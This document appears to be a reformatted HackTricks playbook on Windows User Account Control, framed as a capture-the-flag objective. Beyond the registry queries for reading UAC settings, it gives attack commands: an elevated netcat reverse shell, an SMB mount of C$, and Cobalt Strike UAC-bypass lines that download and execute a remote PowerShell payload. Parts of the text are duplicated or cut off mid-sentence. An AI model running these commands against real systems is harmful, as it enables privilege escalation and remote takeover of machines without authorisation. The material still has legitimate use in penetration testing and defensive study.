# UAC - User Account Control

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-444A4E7A13373DA3`
> Repository: shishirsub10/hacktricks
> Original path: windows-hardening/authentication-credentials-uac-and-efs/uac-user-account-control.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/authentication-credentials-uac-and-efs/uac-user-account-control.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `registry_analysis`
**Platform:** Unknown
**Difficulty:** 

## Description

If EnableLUA=0 or doesn't exist, no UAC for anyone If EnableLua=1 and LocalAccountTokenFilterPolicy=1 , No UAC for anyone If EnableLua=1 and LocalAccountTokenFilterPolicy=0 and FilterAdministratorToken=0, No UAC for RID 500 (Built-in Administrator) If EnableLua=1 and LocalAccountTokenFilterPolicy=0 and FilterAdministratorToken=1, UAC for everyone All this information can be gathered using the metasploit module: post/windows/gather/win_privs You can also check the groups of your user and get the integrity level:

## Concept

If EnableLUA=0 or doesn't exist, no UAC for anyone If EnableLua=1 and LocalAccountTokenFilterPolicy=1 , No UAC for anyone If EnableLua=1 and LocalAccountTokenFilterPolicy=0 and FilterAdministratorToken=0, No UAC for RID 500 (Built-in Administrator) If EnableLua=1 and LocalAccountTokenFilterPolicy=0 and FilterAdministratorToken=1, UAC for everyone All this information can be gathered using the metasploit module: post/windows/gather/win_privs You can also check the groups of your user and get the integrity level:

## Objective

Reproduce the documented solution for UAC - User Account Control and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Check UAC
- Check UAC (command 2)
- UAC disabled
- Very** Basic UAC "bypass" (full file system access)

## Tools

netcat, file

## Phases

### analysis: Check UAC

To confirm if UAC is enabled do: If it's 1 then UAC is activated, if its 0 or it doesn't exist, then UAC is inactive. Then, check which level is configured: If 0 then, UAC won't prompt (like disabled) If 1 the admin is asked for username and password to execute the binary with high rights (on Secure Desktop) If 2 (Always notify me) UAC will always ask for confirmation to the administrator when he tries to execute something with high privileges (on Secure Desktop) If 3 like 1 but not necessary on

Documented artifact:
REG QUERY HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\Policies\System\ /v EnableLUA

HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\Policies\System
    EnableLUA    REG_DWORD    0x1

### analysis: Check UAC (command 2)

To confirm if UAC is enabled do: If it's 1 then UAC is activated, if its 0 or it doesn't exist, then UAC is inactive. Then, check which level is configured: If 0 then, UAC won't prompt (like disabled) If 1 the admin is asked for username and password to execute the binary with high rights (on Secure Desktop) If 2 (Always notify me) UAC will always ask for confirmation to the administrator when he tries to execute something with high privileges (on Secure Desktop) If 3 like 1 but not necessary on

Documented artifact:
REG QUERY HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\Policies\System\ /v ConsentPromptBehaviorAdmin

HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\Policies\System
    ConsentPromptBehaviorAdmin    REG_DWORD    0x5

### analysis: UAC disabled

If UAC is already disabled (ConsentPromptBehaviorAdmin is 0) you can execute a reverse shell with admin privileges (high integrity level) using something like:

```bash
#Put your reverse shell instead of "calc.exe"
Start-Process powershell -Verb runAs "calc.exe"
Start-Process powershell -Verb runAs "C:\Windows\Temp\nc.exe -e powershell {target_ip} 4444"
```

### exploitation: **Very** Basic UAC "bypass" (full file system access)

If you have a shell with a user that is inside the Administrators group you can mount the C$ shared via SMB (file system) local in a new disk and you will have access to everything inside the file system (even Administrator home folder). {% hint style="warning" %} Looks like this trick isn't working anymore {% endhint %}

```bash
net use Z: \\127.0.0.1\c$
cd C$

#Or you could just access it:
dir \\127.0.0.1\c$\Users\Administrator\Desktop
```

### exploitation: UAC bypass with cobalt strike

The Cobalt Strike techniques will only work if UAC is not set at it's max security level Empire and Metasploit also have several modules to bypass the UAC.

```bash
# UAC bypass via token duplication
elevate uac-token-duplication [listener_name]
# UAC bypass via service
elevate svc-exe [listener_name]

# Bypass UAC with Token Duplication
runasadmin uac-token-duplication powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://{target_ip}:80/b'))"
# Bypass UAC with CMSTPLUA COM interface
runasadmin uac-cmstplua powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://{target_ip}:80/b'))"
```

### exploitation: UAC bypass exploits

UACME which is a compilation of several UAC bypass exploits. Note that you will need to compile UACME using visual studio or msbuild. The compilation will create several executables (like Source\Akagi\outout\x64\Debug\Akagi.exe) , you will need to know which one you need.\ You should be careful because some bypasses will prompt some other programs that will alert the user that something is happening. UACME has the build version from which each technique started working. You can search for a tech

Documented artifact:
PS C:\> [environment]::OSVersion.Version

Major  Minor  Build  Revision
-----  -----  -----  --------
10     0      14393  0

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `windows-hardening/authentication-credentials-uac-and-efs/uac-user-account-control.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/authentication-credentials-uac-and-efs/uac-user-account-control.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
